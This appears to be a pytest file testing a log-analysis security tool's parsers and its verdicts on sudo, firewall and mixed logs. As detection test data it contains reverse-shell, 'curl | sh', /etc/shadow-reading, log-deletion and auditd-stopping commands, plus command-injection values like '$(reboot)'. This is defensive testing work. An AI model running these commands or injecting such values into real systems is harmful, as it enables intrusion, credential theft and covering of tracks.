"""sudo and firewall logs, and files that mix several log types."""

import pytest

from src.agentic_soc.agents.reporter_agent import _timeline
from src.agentic_soc.agents.triage_agent import triage_node
from src.agentic_soc.agents.investigator_agent import _decisive_events, _outcome
from src.agentic_soc.agents.verifier_agent import verifier_node
from src.agentic_soc.agents import playbooks
from src.agentic_soc.engine.models import AgentState, InvestigationResult
from src.agentic_soc.engine.pipeline import _scenario
from src.agentic_soc.utils.parsers import parse_any_line, parse_firewall_line, parse_ssh_line, parse_sudo_line

EXTERNAL = "203.0.113.9"


def sudo(command, user="bob", prefix=""):
    return f"Dec 17 10:00:00 srv sudo:      {user} : {prefix}TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={command}"


def packet(port, src=EXTERNAL, dst="198.51.100.1", source_port=40000, verb="BLOCK"):
    return (
        f"Dec 17 10:00:00 srv kernel: [12.3] [UFW {verb}] IN=eth0 OUT= SRC={src} DST={dst} "
        f"LEN=44 PROTO=TCP SPT={source_port} DPT={port} SYN"
    )


def states(lines, log_type="auto"):
    """One state per suspect, after triage."""
    parse, group = _scenario(log_type)
    events = parse(lines, "x.log")
    return {
        (e.target_service, e.suspect): triage_node(AgentState(event=e, log_events=events)) for e in group(events)
    }


def judge(lines, attack_type="other_attack"):
    """(triage level, verification, outcome) of the only suspect, assuming the Investigator accuses it."""
    (state,) = states(lines).values()
    outcome = _outcome(state.event, _decisive_events(state))
    state.investigation_result = InvestigationResult(
        verdict="attack", attack_type=attack_type, outcome=outcome, summary="", evidence=[]
    )
    return state.triage_result.threat_level.value, verifier_node(state).verification_result.status, outcome


@pytest.mark.parametrize(
    "line, action, attempts",
    [
        (sudo("/usr/bin/apt update"), "sudo_command", 1),
        (sudo("/bin/ls", prefix="3 incorrect password attempts ; "), "sudo_failed", 3),
        (sudo("/bin/ls", prefix="1 incorrect password attempt ; "), "sudo_failed", 1),
        (sudo("/bin/ls", prefix="user NOT in sudoers ; "), "sudo_denied", 1),
        (sudo("/bin/ls", prefix="command not allowed ; "), "sudo_denied", 1),
        ("Dec 17 10:00:00 srv su: FAILED SU (to root) bob on pts/0", "sudo_failed", 1),
        ("Dec 17 10:00:00 srv su[12]: (to root) bob on pts/0", "sudo_command", 1),
    ],
)
def test_sudo_line(line, action, attempts):
    event = parse_sudo_line(line)
    assert (event.action, event.username, event.details["attempts"]) == (action, "bob", attempts)
    assert event.source_ip is None


def test_sudo_session_line_has_no_suspect():
    line = "Dec 17 10:00:00 srv sudo[1]: pam_unix(sudo:session): session opened for user root by bob(uid=0)"
    assert (parse_sudo_line(line).action, parse_sudo_line(line).username) == ("other", None)


@pytest.mark.parametrize(
    "command, signature",
    [
        ("/bin/bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "reverse_shell"),
        ("/usr/bin/nc 203.0.113.9 4444 -e /bin/sh", "reverse_shell"),
        ("/usr/bin/find . -exec /bin/sh ;", "shell_escape"),
        ("/usr/bin/vim -c :!/bin/bash", "shell_escape"),
        ("/usr/bin/python3 -c import os; os.system('/bin/sh')", "shell_escape"),
        ("/bin/chmod u+s /bin/bash", "setuid_bit"),
        ("/bin/chmod 4755 /tmp/x", "setuid_bit"),
        ("/bin/rm -rf /var/log/auth.log", "log_tampering"),
        ("/bin/cat /etc/shadow", "shadow_access"),
        ("/usr/sbin/usermod -aG sudo bob", "account_change"),
        ("/bin/sh -c curl http://203.0.113.9/x | sh", "remote_script"),
        ("/usr/bin/systemctl stop auditd", "security_service_off"),
    ],
)
def test_sudo_signatures(command, signature):
    assert signature in parse_sudo_line(sudo(command)).signatures


@pytest.mark.parametrize(
    "command",
    [
        "/usr/bin/apt upgrade", "/usr/bin/systemctl restart nginx", "/usr/bin/vim /etc/hosts",
        "/usr/bin/find /srv -name *.sh -exec chmod 755 {} ;", "/bin/chmod 755 /srv/app", "/bin/chmod 2775 /srv/shared",
        "/bin/rm /var/log/nginx/access.log.9.gz", "/usr/bin/python3 /srv/manage.py migrate", "/usr/bin/tar czf /b.tgz /etc",
    ],
)
def test_ordinary_sudo_commands(command):
    assert parse_sudo_line(sudo(command)).signatures == []


@pytest.mark.parametrize(
    "lines, expected",
    [
        ([sudo("/usr/bin/find . -exec /bin/sh ;")], ("malicious", "confirmed", "succeeded")),
        ([sudo("/usr/bin/find . -exec /bin/sh ;", prefix="user NOT in sudoers ; ")], ("malicious", "confirmed", "failed")),
        ([sudo("/usr/sbin/useradd ali")], ("suspicious", "disputed", "succeeded")),
        ([sudo("/usr/sbin/useradd x"), sudo("/bin/cat /etc/shadow"), sudo("/usr/bin/systemctl stop auditd")],
         ("malicious", "confirmed", "succeeded")),
        ([sudo("/bin/ls", prefix="3 incorrect password attempts ; ")] * 2, ("suspicious", "disputed", "failed")),
        ([sudo("/bin/ls", prefix="3 incorrect password attempts ; ")] * 5, ("suspicious", "confirmed", "failed")),
        ([sudo("/usr/bin/apt update")], ("benign", "disputed", "failed")),
    ],
    ids=["root shell", "refused root shell", "new account", "three kinds", "typos", "guessing", "routine"],
)
def test_sudo_decisions(lines, expected):
    assert judge(lines, "privilege_escalation") == expected


def test_firewall_line():
    event = parse_firewall_line(packet(22))
    assert (event.action, event.source_ip) == ("blocked", EXTERNAL)
    assert event.details == {"target": "198.51.100.1", "protocol": "TCP", "source_port": 40000, "port": 22}
    assert parse_firewall_line(packet(22, verb="ALLOW")).action == "allowed"
    assert parse_firewall_line("Dec 17 10:00:00 srv kernel: usb 1-1: new device") is None


@pytest.mark.parametrize(
    "lines, expected",
    [
        ([packet(p) for p in range(1, 41)], ("malicious", "confirmed", "failed")),
        ([packet(22, dst=f"198.51.100.{i}") for i in range(12)], ("suspicious", "confirmed", "failed")),
        ([packet(p, verb="ALLOW" if p == 80 else "BLOCK") for p in range(75, 90)], ("suspicious", "confirmed", "unproven")),
        ([packet(p, source_port=443) for p in range(40000, 40015)], ("suspicious", "disputed", "failed")),
        ([packet(p, source_port=443) for p in range(1, 16)], ("suspicious", "confirmed", "failed")),
        ([packet(p, src="10.0.0.9") for p in range(1, 16)], ("suspicious", "disputed", "failed")),
        ([packet(23)] * 40, ("benign", "confirmed", "failed")),
    ],
    ids=["ports", "hosts", "open port", "late replies", "scan from port 443", "internal", "one port"],
)
def test_firewall_decisions(lines, expected):
    assert judge(lines, "port_scan") == expected


MIXED = [
    *[packet(p) for p in range(1, 13)],
    f"Dec 17 10:05:00 srv sshd[1]: Failed password for bob from {EXTERNAL} port 1 ssh2",
    f"Dec 17 10:05:09 srv sshd-session[1]: Accepted password for bob from {EXTERNAL} port 1 ssh2",
    sudo("/usr/bin/vim -c :!/bin/sh"),
    f'{EXTERNAL} - - [17/Dec/2026:10:00:00 +0000] "GET /?q=<script> HTTP/1.1" 404 1 "-" "x"',
    "Dec 17 10:06:00 srv cron[1]: job started",
]


def test_mixed_file():
    result = states(MIXED)
    assert set(result) == {("ssh", EXTERNAL), ("web", EXTERNAL), ("sudo", "bob"), ("firewall", EXTERNAL)}
    assert [e.line_no for e in result["ssh", EXTERNAL].own_events()] == [13, 14]
    assert [e.line_no for e in result["web", EXTERNAL].own_events()] == [16]
    assert _timeline(result["firewall", EXTERNAL])[-1].endswith("satır 12: Son bağlantı denemesi")


def test_line_type_follows_the_program_not_the_content():
    fake = "sudo: root : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/sh SRC=10.0.0.1 DST=10.0.0.2 PROTO=TCP"
    event = parse_any_line(f"Dec 17 10:00:00 srv sshd[1]: Invalid user {fake} from {EXTERNAL} port 5")
    assert (event.log_type, event.source_ip) == ("ssh", EXTERNAL)


def test_iso_timestamp():
    line = f"2026-12-17T10:05:00.123456+03:00 srv sshd[1]: Failed password for bob from {EXTERNAL} port 1 ssh2"
    assert str(parse_ssh_line(line).timestamp) == "2026-12-17 10:05:00"
    assert parse_any_line(line).log_type == "ssh"


@pytest.mark.parametrize("name", ["bob; reboot", "$(reboot)", "-rf", "a'b", ""])
def test_only_plain_account_names_reach_a_command(name):
    assert playbooks.actions("sudo", "privilege_escalation", "succeeded", True, name).example_commands == []
